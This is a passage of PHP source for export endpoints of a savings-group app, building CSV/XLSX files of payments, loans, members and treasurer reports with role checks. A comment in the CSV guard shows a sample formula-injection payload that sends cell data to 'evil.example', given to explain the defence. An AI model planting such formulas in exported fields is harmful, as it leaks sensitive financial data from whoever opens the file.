<?php
/**
 * Export endpoints for admins/senior_admins/treasurers: payments, loans,
 * members and the treasurer's cycle report (exports.statement lives in
 * statement.php and reuses export_emit()).
 *
 * Every export downloads as .xlsx (default) or .csv (?format=csv), NOT the
 * JSON envelope every other handler uses: export_emit() builds the whole file
 * in memory and hands it to file_download() (api/lib/http.php), which sets the
 * download headers and exits before the JSON envelope can append.
 *
 * Shape: one shared filter parser (export_parse_request) runs BEFORE
 * require_role, so a malformed filter is a 422 exactly like the year check;
 * the uid scope (admin's unknown uid -> 404) runs AFTER it. Each export is a
 * pure row builder export_rows_<x>(PDO, scope, filters) returning a sheet spec
 * (no $_GET, no json_*, no role check) + export_emit(), so the workbook
 * (SHEETS_PLAN task 4) can call the same builders with a member-forced uid.
 *
 * MONEY SEMANTICS — same rules as payments.php / loans.php / cycle.php,
 * never re-derived differently here:
 *   loans.status has NO 'active' value. Money that has left the box is
 *   approved|disbursed|completed|defaulted.
 *   payments.approvalStatus: only approved|completed are real, verified
 *   money. A pending claim is never counted as received.
 *
 * Money cells are carried as INT minor units (export_minor, exact, signed).
 * The CSV writes them back with money_from_minor() — for DECIMAL(15,2)
 * columns this is byte-identical to the DB string, so the CSV content is the
 * same as before; xlsx_build() writes them as 2-dp numbers.
 *
 * Every endpoint re-checks the caller's role server-side via require_role()
 * against the members table — a groupId in the query string is never an
 * authorization claim by itself.
 */

require_once __DIR__ . '/../lib/http.php';
require_once __DIR__ . '/../lib/session.php';
require_once __DIR__ . '/../lib/money.php';
require_once __DIR__ . '/../lib/xlsx.php';
require_once __DIR__ . '/../../config/database.php';
require_once __DIR__ . '/cycle.php';
// C2c: payment_fetch_rules / payment_obligation_closed (closed at share-out).
require_once __DIR__ . '/payments.php';

// Same admin-equivalent gate as the rest of the treasurer-facing endpoints.
const EXPORT_ADMIN_ROLES = ['admin', 'senior_admin', 'treasurer'];

// Loans whose principal actually left the box. Mirrors CYCLE_BORROWED_STATUSES
// in cycle.php, but ALSO includes 'defaulted' — money that left the box and was
// never recovered is still money that left the box.
const EXPORT_LOAN_DISBURSED_STATUSES = ['approved', 'disbursed', 'completed', 'defaulted'];

// Only these count as real, verified money — never a 'pending' claim.
const EXPORT_PAYMENT_SETTLED_STATUSES = ['approved', 'completed'];

// The shared filter vocabulary (SHEETS_PLAN D10).
const EXPORT_FILTER_NAMES = ['format', 'from', 'to', 'uid', 'type', 'status'];
const EXPORT_FILTER_TYPES = ['seed_money', 'monthly_contribution', 'service_fee', 'loan_repayment', 'penalty'];
const EXPORT_FILTER_STATUSES = ['pending', 'approved', 'rejected'];
// payments.paymentType values (the other filter types live in other tables).
const EXPORT_PAYMENT_TYPES = ['seed_money', 'monthly_contribution', 'service_fee'];

const EXPORT_XLSX_MIME = 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet';

if (!function_exists('export_require_group_id')) {
    function export_require_group_id(): string
    {
        $groupId = (string) ($_GET['groupId'] ?? '');
        if ($groupId === '') {
            json_error('groupId is required.', 422);
        }
        return $groupId;
    }
}

if (!function_exists('export_optional_year')) {
    /**
     * Bounded exactly like list_payments' year param: absent means "no filter".
     */
    function export_optional_year(): ?int
    {
        if (!isset($_GET['year']) || $_GET['year'] === '') {
            return null;
        }
        $year = (int) $_GET['year'];
        if ($year < 2000 || $year > 2100) {
            json_error('year is not a valid year.', 422);
        }
        return $year;
    }
}

if (!function_exists('export_parse_format')) {
    /** ?format=xlsx|csv; absent or empty = xlsx. Anything else -> 422. */
    function export_parse_format(): string
    {
        $raw = $_GET['format'] ?? null;
        if ($raw === null || $raw === '') {
            return 'xlsx';
        }
        if (!is_string($raw) || !in_array($raw, ['xlsx', 'csv'], true)) {
            json_error('format must be xlsx or csv.', 422);
        }
        return $raw;
    }
}

if (!function_exists('export_parse_date')) {
    /** A strict, real Y-m-d date (1900-2100) or a 422. */
    function export_parse_date(string $name, $raw): string
    {
        if (!is_string($raw) || !preg_match('/^(\d{4})-(\d{2})-(\d{2})$/', $raw, $m)
            || !checkdate((int) $m[2], (int) $m[3], (int) $m[1])
            || (int) $m[1] < 1900 || (int) $m[1] > 2100) {
            json_error($name . ' must be a date (YYYY-MM-DD).', 422);
        }
        return $raw;
    }
}

if (!function_exists('export_parse_list')) {
    /** Comma-separated list of allowed values; empty -> null (no filter). */
    function export_parse_list(string $name, $raw, array $allowed): ?array
    {
        if (!is_string($raw)) {
            json_error($name . ' has an unknown value.', 422);
        }
        $out = [];
        foreach (explode(',', $raw) as $part) {
            $part = trim($part);
            if ($part === '') {
                continue;
            }
            if (!in_array($part, $allowed, true)) {
                json_error($name . ' has an unknown value.', 422);
            }
            $out[$part] = true;
        }
        return $out === [] ? null : array_keys($out);
    }
}

if (!function_exists('export_parse_request')) {
    /**
     * The ONE filter parser for every export (and the workbook/preview of
     * task 4). Shape checks only — no DB, no role — so it runs before
     * require_role. $accepted lists the filters this export takes ('format'
     * is always taken); a known filter sent to an export that does not take it
     * is a 422, never silently ignored. Unknown parameter NAMES (action,
     * groupId, year, cache-busters) are left alone.
     *
     * @return array{format:string, from:?string, to:?string, uid:?string, types:?array, statuses:?array}
     */
    function export_parse_request(array $accepted): array
    {
        $accepted[] = 'format';
        $f = ['format' => export_parse_format(), 'from' => null, 'to' => null, 'uid' => null,
            'types' => null, 'statuses' => null];

        foreach (EXPORT_FILTER_NAMES as $name) {
            if ($name === 'format' || !array_key_exists($name, $_GET)) {
                continue;
            }
            $raw = $_GET[$name];
            if ($raw === '' || $raw === null) {
                continue;
            }
            if (!in_array($name, $accepted, true)) {
                json_error($name . ' is not a filter for this export.', 422);
            }
            switch ($name) {
                case 'from':
                case 'to':
                    $f[$name] = export_parse_date($name, $raw);
                    break;
                case 'uid':
                    if (!is_string($raw)) {
                        json_error('uid has an unknown value.', 422);
                    }
                    $uid = trim($raw);
                    $f['uid'] = $uid === '' ? null : $uid;
                    break;
                case 'type':
                    $f['types'] = export_parse_list('type', $raw, EXPORT_FILTER_TYPES);
                    break;
                case 'status':
                    $f['statuses'] = export_parse_list('status', $raw, EXPORT_FILTER_STATUSES);
                    break;
            }
        }

        if ($f['from'] !== null && $f['to'] !== null && strcmp($f['from'], $f['to']) > 0) {
            json_error('from must be on or before to.', 422);
        }
        return $f;
    }
}

if (!function_exists('export_resolve_scope')) {
    /**
     * Who the rows are for. Runs AFTER require_role ($caller = its result).
     *   - admin role: no uid = the whole group; a uid must be a member of THIS
     *     group (any status), else 404 (statement.php:340 pattern).
     *   - any other role: forced to the caller's own uid; a foreign uid is a
     *     403, never a silent swap.
     *
     * @return array{groupId:string, uid:?string}
     */
    function export_resolve_scope(PDO $pdo, string $groupId, array $caller, ?string $uid): array
    {
        $callerUid = (string) $caller['uid'];
        if (!in_array((string) $caller['role'], EXPORT_ADMIN_ROLES, true)) {
            if ($uid !== null && $uid !== $callerUid) {
                json_error('You may only export your own records.', 403);
            }
            return ['groupId' => $groupId, 'uid' => $callerUid];
        }
        if ($uid === null) {
            return ['groupId' => $groupId, 'uid' => null];
        }
        $stmt = $pdo->prepare('SELECT 1 FROM members WHERE groupId = :groupId AND uid = :uid LIMIT 1');
        $stmt->execute([':groupId' => $groupId, ':uid' => $uid]);
        if ($stmt->fetchColumn() === false) {
            json_error('That member is not in this group.', 404);
        }
        return ['groupId' => $groupId, 'uid' => $uid];
    }
}

if (!function_exists('export_minor')) {
    /**
     * A DB DECIMAL / money string as signed int minor units; null or '' stays
     * null (an empty cell, never 0.00). Anything else is a server fault.
     */
    function export_minor($value): ?int
    {
        if ($value === null || $value === '') {
            return null;
        }
        if (!is_string($value) || !preg_match('/^(-?)(\d{1,13})(?:\.(\d{1,2}))?$/', trim($value), $m)) {
            throw new InvalidArgumentException('export: invalid money value');
        }
        $minor = (int) $m[2] * 100 + (int) str_pad($m[3] ?? '', 2, '0', STR_PAD_RIGHT);
        return $m[1] === '-' ? -$minor : $minor;
    }
}

if (!function_exists('export_date_where')) {
    /**
     * " AND col >= from AND col < to+1day" (inclusive whole days; a NULL col
     * drops out). Appends the bound params.
     */
    function export_date_where(string $col, array $filters, array &$params): string
    {
        $sql = '';
        if (($filters['from'] ?? null) !== null) {
            $sql .= ' AND ' . $col . ' >= :dateFrom';
            $params[':dateFrom'] = $filters['from'] . ' 00:00:00';
        }
        if (($filters['to'] ?? null) !== null) {
            $next = (new DateTimeImmutable($filters['to'] . ' 00:00:00', new DateTimeZone('UTC')))->modify('+1 day');
            $sql .= ' AND ' . $col . ' < :dateToNext';
            $params[':dateToNext'] = $next->format('Y-m-d') . ' 00:00:00';
        }
        return $sql;
    }
}

if (!function_exists('export_csv_cell')) {
    /**
     * Neutralise CSV FORMULA INJECTION.
     *
     * Several exported columns are MEMBER-AUTHORED free text (payment `notes`,
     * loan `purpose`, and even `fullName`). Excel / LibreOffice / Sheets treat a
     * cell beginning with = + - @ (or a leading tab/CR) as a FORMULA, so a member
     * could write a note like:
     *
     *     =HYPERLINK("https://evil.example/?leak="&A1,"Click for receipt")
     *
     * ...and it would execute in the spreadsheet of the treasurer — precisely the
     * person with the most authority and the most sensitive file open. The data is
     * not "trusted" just because it came back out of our own database.
     *
     * Prefixing with a single quote makes the spreadsheet treat the cell as text.
     * The value is unchanged for any non-formula cell, so money columns
     * ("1000000.00") and dates are emitted exactly as-is.
     */
    function export_csv_cell($value): string
    {
        $value = (string) $value;
        if ($value === '') {
            return $value;
        }
        if (strpbrk($value[0], "=+-@\t\r") !== false) {
            return "'" . $value;
        }
        return $value;
    }
}

if (!function_exists('export_csv_row')) {
    /** fputcsv() with every cell passed through the formula-injection guard. */
    function export_csv_row($out, array $row): void
    {
        fputcsv($out, array_map('export_csv_cell', $row), ',', '"', '\\');
    }
}

if (!function_exists('export_csv_value')) {
    /** One typed sheet value as its CSV text (money via money_from_minor). */
    function export_csv_value($value, string $type): string
    {
        if ($value === null) {
            return '';
        }
        if ($type === 'money') {
            return money_from_minor((int) $value);
        }
        return (string) $value;
    }
}

if (!function_exists('export_xlsx_when')) {
    /**
     * A date/datetime cell value xlsx_build accepts, or null. A zero / pre-1900
     * / unparsable DB date becomes an empty cell in the xlsx only (the CSV
     * keeps the raw text). A bare Y-m-d in a datetime column is midnight.
     */
    function export_xlsx_when($value, string $type): ?string
    {
        if ($value === null || $value === '' || !is_string($value)) {
            return null;
        }
        try {
            if ($type === 'date') {
                bn_xlsx_date_serial($value);
                return $value;
            }
            if (preg_match('/^\d{4}-\d{2}-\d{2}$/', $value)) {
                $value .= ' 00:00';
            }
            bn_xlsx_datetime_serial($value);
            return $value;
        } catch (InvalidArgumentException $e) {
            return null;
        }
    }
}

if (!function_exists('export_sheet_for_xlsx')) {
    /** A row-builder sheet spec made safe for xlsx_build (date cells only). */
    function export_sheet_for_xlsx(array $sheet): array
    {
        $types = array_map(static fn ($c) => (string) ($c['type'] ?? 'text'), $sheet['columns']);
        $fix = static function (array $row) use ($types): array {
            foreach ($row as $i => $v) {
                if (($types[$i] ?? 'text') === 'date' || ($types[$i] ?? 'text') === 'datetime') {
                    $row[$i] = export_xlsx_when($v, $types[$i]);
                }
            }
            return $row;
        };
        $sheet['rows'] = array_map($fix, $sheet['rows'] ?? []);
        if (isset($sheet['totals'])) {
            $sheet['totals'] = $fix($sheet['totals']);
        }
        return $sheet;
    }
}

if (!function_exists('export_filename')) {
    /** "<name>-<groupId>-<Y-m-d>.<ext>" from [A-Za-z0-9_-] only (no header injection). */
    function export_filename(string $name, string $groupId, string $ext): string
    {
        $clean = static fn (string $s, int $max): string => substr(preg_replace('/[^A-Za-z0-9_-]/', '', $s) ?? '', 0, $max);
        return $clean($name, 40) . '-' . $clean($groupId, 64) . '-' . date('Y-m-d') . '.' . $ext;
    }
}

if (!function_exists('export_emit')) {
    /**
     * Build the file in memory and download it. $sheets = row-builder sheet
     * specs (name, columns [{header, type, width}], rows, optional totals).
     * CSV: one sheet; header row, data rows, then the totals row (if any) as
     * the last row, every cell through the formula guard. xlsx: xlsx_build.
     */
    function export_emit(string $name, string $groupId, string $format, array $sheets): void
    {
        if ($format === 'csv') {
            if (count($sheets) !== 1) {
                throw new LogicException('export_emit: a CSV holds exactly one sheet');
            }
            $sheet = $sheets[0];
            $types = array_map(static fn ($c) => (string) ($c['type'] ?? 'text'), $sheet['columns']);
            $out = fopen('php://temp', 'r+');
            export_csv_row($out, array_map(static fn ($c) => (string) $c['header'], $sheet['columns']));
            $rows = $sheet['rows'];
            if (isset($sheet['totals'])) {
                $rows[] = $sheet['totals'];
            }
            foreach ($rows as $row) {
                $cells = [];
                foreach ($row as $i => $v) {
                    $cells[] = export_csv_value($v, $types[$i] ?? 'text');
                }
                export_csv_row($out, $cells);
            }
            rewind($out);
            $bytes = (string) stream_get_contents($out);
            fclose($out);
            file_download($bytes, 'text/csv; charset=utf-8', export_filename($name, $groupId, 'csv'));
            return;
        }

        $bytes = xlsx_build(array_map('export_sheet_for_xlsx', array_values($sheets)), true);
        file_download($bytes, EXPORT_XLSX_MIME, export_filename($name, $groupId, 'xlsx'));
    }
}

if (!function_exists('export_rows_payments')) {
    /**
     * Contribution/seed/service-fee payment rows. scope{groupId, uid|null};
     * filters: year, from/to (paidAt), types, statuses (approved includes
     * completed; 'unpaid' rows and a NULL paidAt drop out under a filter).
     */
    function export_rows_payments(PDO $pdo, array $scope, array $filters): array
    {
        $sql = 'SELECT p.uid, m.fullName AS memberName, p.paymentType, p.year, p.month, '
            . 'p.totalAmount, p.amountPaid, p.arrears, p.approvalStatus, p.paidAt, '
            . 'p.approvedAt, p.paymentMethod, p.notes, p.dueDate, m.joinedAt '
            . 'FROM payments p '
            . 'JOIN members m ON m.groupId = p.groupId AND m.uid = p.uid '
            . 'WHERE p.groupId = :groupId';
        $params = [':groupId' => (string) $scope['groupId']];

        if (($scope['uid'] ?? null) !== null) {
            $sql .= ' AND p.uid = :uid';
            $params[':uid'] = (string) $scope['uid'];
        }
        if (($filters['year'] ?? null) !== null) {
            $sql .= ' AND p.year = :year';
            $params[':year'] = (int) $filters['year'];
        }
        $sql .= export_date_where('p.paidAt', $filters, $params);
        if (($filters['types'] ?? null) !== null) {
            $types = array_values(array_intersect(EXPORT_PAYMENT_TYPES, $filters['types']));
            if ($types === []) {
                $sql .= ' AND 1 = 0';
            } else {
                $ph = [];
                foreach ($types as $i => $t) {
                    $ph[] = ':type' . $i;
                    $params[':type' . $i] = $t;
                }
                $sql .= ' AND p.paymentType IN (' . implode(', ', $ph) . ')';
            }
        }
        if (($filters['statuses'] ?? null) !== null) {
            $db = [];
            foreach ($filters['statuses'] as $s) {
                $db = array_merge($db, $s === 'approved' ? EXPORT_PAYMENT_SETTLED_STATUSES : [$s]);
            }
            $ph = [];
            foreach (array_values(array_unique($db)) as $i => $s) {
                $ph[] = ':status' . $i;
                $params[':status' . $i] = $s;
            }
            $sql .= ' AND p.approvalStatus IN (' . implode(', ', $ph) . ')';
        }

        $sql .= ' ORDER BY m.fullName ASC, p.paymentType ASC, '
            . "FIELD(p.month, 'January','February','March','April','May','June',"
            . "'July','August','September','October','November','December')";

        $stmt = $pdo->prepare($sql);
        $stmt->execute($params);

        // C2c: an obligation closed at a settled share-out (owner 2026-12-08)
        // exports as nothing owed, status "Not paid - cycle closed".
        $rules = payment_fetch_rules($pdo, (string) $scope['groupId']);

        $rows = [];
        while (($row = $stmt->fetch()) !== false) {
            // Only a row with money still unpaid is closed (a paid row keeps its status).
            $closed = export_minor($row['arrears']) > 0
                && payment_obligation_closed(
                    // Only for a share-out window THIS member was in.
                    payment_rules_for_member(
                        $rules,
                        $row['joinedAt'] === null ? null : (string) $row['joinedAt'],
                        (string) $row['uid']
                    ),
                    $row['dueDate'] === null ? null : (string) $row['dueDate'],
                    payment_obligation_key(
                        (string) $row['paymentType'],
                        (int) $row['year'],
                        $row['month'] === null ? null : (string) $row['month']
                    )
                );
            $rows[] = [
                $row['memberName'],
                $row['paymentType'],
                (int) $row['year'],
                $row['month'],
                export_minor($row['totalAmount']),
                export_minor($row['amountPaid']),
                $closed ? 0 : export_minor($row['arrears']),
                $closed ? PAYMENT_CLOSED_LABEL : $row['approvalStatus'],
                $row['paidAt'],
                $row['approvedAt'],
                $row['paymentMethod'],
                $row['notes'],
                $row['uid'],
            ];
        }

        return [
            'name' => 'Payments',
            'columns' => [
                ['header' => 'Member', 'type' => 'text', 'width' => 24],
                ['header' => 'Payment Type', 'type' => 'text', 'width' => 20],
                ['header' => 'Year', 'type' => 'int', 'width' => 8],
                ['header' => 'Month', 'type' => 'text', 'width' => 12],
                ['header' => 'Amount Due', 'type' => 'money', 'width' => 14],
                ['header' => 'Amount Paid', 'type' => 'money', 'width' => 14],
                ['header' => 'Still Owed', 'type' => 'money', 'width' => 14],
                ['header' => 'Status', 'type' => 'text', 'width' => 12],
                ['header' => 'Paid On', 'type' => 'datetime', 'width' => 18],
                ['header' => 'Approved On', 'type' => 'datetime', 'width' => 18],
                ['header' => 'Method', 'type' => 'text', 'width' => 14],
                ['header' => 'Notes', 'type' => 'text', 'width' => 30],
                ['header' => 'Member ID', 'type' => 'text', 'width' => 24],
            ],
            'rows' => $rows,
        ];
    }
}

if (!function_exists('export_payments')) {
    /**
     * GET exports.payments — contribution/seed/service-fee payment rows for
     * the group. Filters: year, format, from, to, uid, type, status.
     */
    function export_payments(): void
    {
        $groupId = export_require_group_id();
        $year = export_optional_year();
        $filters = export_parse_request(['from', 'to', 'uid', 'type', 'status']);
        $filters['year'] = $year;

        $caller = require_role($groupId, EXPORT_ADMIN_ROLES);

        $pdo = getDbConnection();
        $scope = export_resolve_scope($pdo, $groupId, $caller, $filters['uid']);

        export_emit('payments', $groupId, $filters['format'], [export_rows_payments($pdo, $scope, $filters)]);
    }
}

if (!function_exists('export_rows_loans')) {
    /** Loan rows. scope{groupId, uid|null (borrowerId)}; filters: from/to (requestedAt). */
    function export_rows_loans(PDO $pdo, array $scope, array $filters): array
    {
        $sql = 'SELECT loanId, loanNumber, borrowerName, principalAmount, approvedAmount, '
            . 'repaymentPeriod, totalInterest, totalRepayment, amountRepaid, '
            . 'remainingBalance, penaltiesCharged, status, isForced, requestedAt, '
            . 'approvedAt, purpose '
            . 'FROM loans WHERE groupId = :groupId';
        $params = [':groupId' => (string) $scope['groupId']];
        if (($scope['uid'] ?? null) !== null) {
            $sql .= ' AND borrowerId = :uid';
            $params[':uid'] = (string) $scope['uid'];
        }
        $sql .= export_date_where('requestedAt', $filters, $params);
        $sql .= ' ORDER BY requestedAt ASC';

        $stmt = $pdo->prepare($sql);
        $stmt->execute($params);

        $rows = [];
        while (($row = $stmt->fetch()) !== false) {
            $rows[] = [
                $row['loanNumber'],
                $row['borrowerName'],
                export_minor($row['principalAmount']),
                export_minor($row['approvedAmount']),
                $row['repaymentPeriod'] === null ? null : (int) $row['repaymentPeriod'],
                export_minor($row['totalInterest']),
                export_minor($row['totalRepayment']),
                export_minor($row['amountRepaid']),
                export_minor($row['remainingBalance']),
                export_minor($row['penaltiesCharged']),
                $row['status'],
                (int) $row['isForced'] === 1 ? 'Yes' : 'No',
                $row['requestedAt'],
                $row['approvedAt'],
                $row['purpose'],
                $row['loanId'],
            ];
        }

        return [
            'name' => 'Loans',
            'columns' => [
                ['header' => 'Loan No.', 'type' => 'text', 'width' => 14],
                ['header' => 'Borrower', 'type' => 'text', 'width' => 24],
                ['header' => 'Principal', 'type' => 'money', 'width' => 14],
                ['header' => 'Approved Amount', 'type' => 'money', 'width' => 16],
                ['header' => 'Term (months)', 'type' => 'int', 'width' => 12],
                ['header' => 'Total Interest', 'type' => 'money', 'width' => 14],
                ['header' => 'Total Repayable', 'type' => 'money', 'width' => 16],
                ['header' => 'Repaid', 'type' => 'money', 'width' => 14],
                ['header' => 'Still Owed', 'type' => 'money', 'width' => 14],
                ['header' => 'Penalties Charged', 'type' => 'money', 'width' => 16],
                ['header' => 'Status', 'type' => 'text', 'width' => 12],
                ['header' => 'Forced Loan', 'type' => 'text', 'width' => 10],
                ['header' => 'Requested On', 'type' => 'datetime', 'width' => 18],
                ['header' => 'Approved On', 'type' => 'datetime', 'width' => 18],
                ['header' => 'Purpose', 'type' => 'text', 'width' => 30],
                ['header' => 'Loan ID', 'type' => 'text', 'width' => 34],
            ],
            'rows' => $rows,
        ];
    }
}

if (!function_exists('export_loans')) {
    /**
     * GET exports.loans — loans in the group. Filters: format, from, to, uid.
     */
    function export_loans(): void
    {
        $groupId = export_require_group_id();
        $filters = export_parse_request(['from', 'to', 'uid']);

        $caller = require_role($groupId, EXPORT_ADMIN_ROLES);

        $pdo = getDbConnection();
        $scope = export_resolve_scope($pdo, $groupId, $caller, $filters['uid']);

        export_emit('loans', $groupId, $filters['format'], [export_rows_loans($pdo, $scope, $filters)]);
    }
}

if (!function_exists('export_rows_members')) {
    /**
     * The group roster (admin only). Never a password hash or any column
     * outside the listed set.
     */
    function export_rows_members(PDO $pdo, array $scope, array $filters): array
    {
        $sql = 'SELECT uid, fullName, email, phone, role, status, joinedAt, seedMoneyPaid, '
            . 'monthlyContributionsCurrent, eligibleForLoan '
            . 'FROM members WHERE groupId = :groupId';
        $params = [':groupId' => (string) $scope['groupId']];
        // SC9: a uid-scoped caller (e.g. a member-forced scope) sees one row only.
        if (($scope['uid'] ?? null) !== null) {
            $sql .= ' AND uid = :uid';
            $params[':uid'] = (string) $scope['uid'];
        }
        $stmt = $pdo->prepare($sql . ' ORDER BY joinedAt ASC');
        $stmt->execute($params);

        $rows = [];
        while (($row = $stmt->fetch()) !== false) {
            $rows[] = [
                $row['fullName'],
                $row['email'],
                $row['phone'],
                $row['role'],
                $row['status'],
                $row['joinedAt'],
                (int) $row['seedMoneyPaid'] === 1 ? 'Yes' : 'No',
                (int) $row['monthlyContributionsCurrent'] === 1 ? 'Yes' : 'No',
                (int) $row['eligibleForLoan'] === 1 ? 'Yes' : 'No',
                $row['uid'],
            ];
        }

        return [
            'name' => 'Members',
            'columns' => [
                ['header' => 'Name', 'type' => 'text', 'width' => 24],
                ['header' => 'Email', 'type' => 'text', 'width' => 28],
                ['header' => 'Phone', 'type' => 'text', 'width' => 16],
                ['header' => 'Role', 'type' => 'text', 'width' => 14],
                ['header' => 'Status', 'type' => 'text', 'width' => 12],
                ['header' => 'Joined On', 'type' => 'datetime', 'width' => 18],
                ['header' => 'Seed Money Paid', 'type' => 'text', 'width' => 14],
                ['header' => 'Contributions Up To Date', 'type' => 'text', 'width' => 20],
                ['header' => 'Eligible For Loan', 'type' => 'text', 'width' => 14],
                ['header' => 'Member ID', 'type' => 'text', 'width' => 24],
            ],
            'rows' => $rows,
        ];
    }
}

if (!function_exists('export_members')) {
    /** GET exports.members — the group roster. Filters: format only. */
    function export_members(): void
    {
        $groupId = export_require_group_id();
        $filters = export_parse_request([]);

        require_role($groupId, EXPORT_ADMIN_ROLES);

        $pdo = getDbConnection();
        $scope = ['groupId' => $groupId, 'uid' => null];

        export_emit('members', $groupId, $filters['format'], [export_rows_members($pdo, $scope, $filters)]);
    }
}

if (!function_exists('export_rows_report')) {
    /**
     * The treasurer's per-member financial summary, plus a TOTALS row
     * (summed in minor units here, never by the writer).
     *
     * Reuses cycle.php's cycle_collect_member_figures() / cycle_window() so
     * the status rules (settled contributions, money-left-the-box loans,
     * interest actually paid) can never drift from the cycle-equity view or
     * the payout preview. outstandingLoanBalance and arrears are the only
     * figures not already produced by that engine, so they are queried here
     * directly, with the same settled/borrowed status lists.
     */
    function export_rows_report(PDO $pdo, array $scope, array $filters): array
    {
        $groupId = (string) $scope['groupId'];

        [$cycleStart, $cycleEnd] = cycle_window($pdo, $groupId);
        $figures = cycle_collect_member_figures($pdo, $groupId, $cycleStart, $cycleEnd);

        // outstandingLoanBalance: remainingBalance summed over this member's
        // loans that are money-left-the-box (never a pending/rejected loan).
        $loanPlaceholders = implode(', ', array_fill(0, count(EXPORT_LOAN_DISBURSED_STATUSES), '?'));
        $balanceStmt = $pdo->prepare(
            'SELECT borrowerId, SUM(remainingBalance) AS balance FROM loans '
            . 'WHERE groupId = ? AND status IN (' . $loanPlaceholders . ') '
            . 'GROUP BY borrowerId'
        );
        $balanceStmt->execute(array_merge([$groupId], EXPORT_LOAN_DISBURSED_STATUSES));
        $balanceByUid = [];
        foreach ($balanceStmt->fetchAll() as $row) {
            $balanceByUid[(string) $row['borrowerId']] = cycle_minor($row['balance']);
        }

        // arrears: sum of the group's current contribution arrears per member,
        // straight from the payments ledger (arrears is only ever positive on
        // an unsettled row, so no status filter is needed beyond the group).
        // C2c: an obligation closed at a settled share-out is not owed (owner
        // 2026-12-08), so its row's arrears is left out; summed in minor units.
        // Only for a share-out window THIS member was in (joinedAt per uid).
        $rules = payment_fetch_rules($pdo, $groupId);
        $joinedByUid = payment_member_joined_map($pdo, $groupId);
        $arrearsStmt = $pdo->prepare(
            'SELECT uid, paymentType, year, month, arrears, dueDate FROM payments WHERE groupId = :groupId'
        );
        $arrearsStmt->execute([':groupId' => $groupId]);
        $arrearsByUid = [];
        foreach ($arrearsStmt->fetchAll() as $row) {
            $uid = (string) $row['uid'];
            if (payment_obligation_closed(
                payment_rules_for_member($rules, $joinedByUid[$uid] ?? null, $uid),
                $row['dueDate'] === null ? null : (string) $row['dueDate'],
                payment_obligation_key(
                    (string) $row['paymentType'],
                    (int) $row['year'],
                    $row['month'] === null ? null : (string) $row['month']
                )
            )) {
                continue;
            }
            $arrearsByUid[$uid] = ($arrearsByUid[$uid] ?? 0) + cycle_minor($row['arrears']);
        }

        $totalContributedMinor = 0;
        $totalBorrowedMinor = 0;
        $totalInterestPaidMinor = 0;
        $totalOutstandingMinor = 0;
        $totalArrearsMinor = 0;
        $rows = [];

        foreach ($figures as $row) {
            $uid = $row['uid'];
            $outstandingMinor = $balanceByUid[$uid] ?? 0;
            $arrearsMinor = $arrearsByUid[$uid] ?? 0;

            $totalContributedMinor += $row['contributedMinor'];
            $totalBorrowedMinor += $row['borrowedMinor'];
            $totalInterestPaidMinor += $row['interestPaidMinor'];
            $totalOutstandingMinor += $outstandingMinor;
            $totalArrearsMinor += $arrearsMinor;

            $rows[] = [
                $row['fullName'],
                (int) $row['contributedMinor'],
                (int) $row['borrowedMinor'],
                (int) $row['interestPaidMinor'],
                (int) $outstandingMinor,
                (int) $arrearsMinor,
                $uid,
            ];
        }

        return [
            'name' => 'Report',
            'columns' => [
                ['header' => 'Name', 'type' => 'text', 'width' => 24],
                ['header' => 'Total Contributed', 'type' => 'money', 'width' => 16],
                ['header' => 'Total Borrowed', 'type' => 'money', 'width' => 16],
                ['header' => 'Interest Paid', 'type' => 'money', 'width' => 14],
                ['header' => 'Loan Balance', 'type' => 'money', 'width' => 14],
                ['header' => 'Arrears', 'type' => 'money', 'width' => 14],
                ['header' => 'Member ID', 'type' => 'text', 'width' => 24],
            ],
            'rows' => $rows,
            'totals' => [
                'TOTALS',
                (int) $totalContributedMinor,
                (int) $totalBorrowedMinor,
                (int) $totalInterestPaidMinor,
                (int) $totalOutstandingMinor,
                (int) $totalArrearsMinor,
                null,
            ],
        ];
    }
}

if (!function_exists('export_report')) {
    /** GET exports.report — the treasurer's cycle report. Filters: format only. */
    function export_report(): void
    {
        $groupId = export_require_group_id();
        $filters = export_parse_request([]);

        require_role($groupId, EXPORT_ADMIN_ROLES);

        $pdo = getDbConnection();
        $scope = ['groupId' => $groupId, 'uid' => null];

        export_emit('report', $groupId, $filters['format'], [export_rows_report($pdo, $scope, $filters)]);
    }
}

/*
 * ---------------------------------------------------------------------------
 * Accounting workbook (SHEETS_PLAN task 4): GET exports.workbook (the file)
 * and GET exports.preview (the counts). Both go through ONE builder,
 * export_workbook_sheets(), so the preview counts are count($sheet['rows'])
 * of the very sheets the file is written from and cannot drift.
 *
 * Scope (SC9): every sheet is limited by groupId AND, when the scope has a
 * uid, by the member column of its own table: payments.uid, loans.borrowerId,
 * loan_payments joined to loans (borrowerId), penalty_settlements.uid,
 * cycle_payouts.uid, members.uid (exits). Any member role may call; a member
 * is forced to their own uid (foreign uid -> 403), an admin's unknown uid is a
 * 404 (export_resolve_scope). No actor columns (approvedBy, settledBy, ...)
 * are written, so no other person's id or name reaches a member's file.
 *
 * CSV of a multi-sheet workbook = ONE file with a section per sheet: a title
 * line holding the sheet name, that sheet's header row, its rows, then one
 * blank line before the next section.
 * ---------------------------------------------------------------------------
 */

const EXPORT_ANY_MEMBER_ROLES = ['member', 'admin', 'senior_admin', 'treasurer'];
const EXPORT_WORKBOOK_FILTERS = ['from', 'to', 'uid', 'type', 'status'];

if (!function_exists('export_in_list')) {
    /** " AND col IN (:pfx0, ...)" for a non-empty value list; binds the params. */
    function export_in_list(string $col, string $prefix, array $values, array &$params): string
    {
        $ph = [];
        foreach (array_values($values) as $i => $v) {
            $ph[] = ':' . $prefix . $i;
            $params[':' . $prefix . $i] = $v;
        }
        return ' AND ' . $col . ' IN (' . implode(', ', $ph) . ')';
    }
}

if (!function_exists('export_rows_repayments')) {
    /**
     * Loan repayment rows. scope{groupId, uid|null}: the uid is matched on the
     * LOAN's borrowerId (SC9). filters: from/to (lp.paidAt), statuses
     * (pending|approved|rejected, loan_payments has no 'completed').
     */
    function export_rows_repayments(PDO $pdo, array $scope, array $filters): array
    {
        $sql = 'SELECT lp.paymentId, l.loanNumber, l.borrowerName, l.borrowerId, lp.amount, '
            . 'lp.principalPortion, lp.interestPortion, lp.rolloverInterestPortion, lp.penaltyPortion, '
            . 'lp.status, lp.paidAt, lp.approvedAt, lp.paymentMethod, lp.notes '
            . 'FROM loan_payments lp '
            . 'JOIN loans l ON l.loanId = lp.loanId AND l.groupId = lp.groupId '
            . 'WHERE lp.groupId = :groupId';
        $params = [':groupId' => (string) $scope['groupId']];
        if (($scope['uid'] ?? null) !== null) {
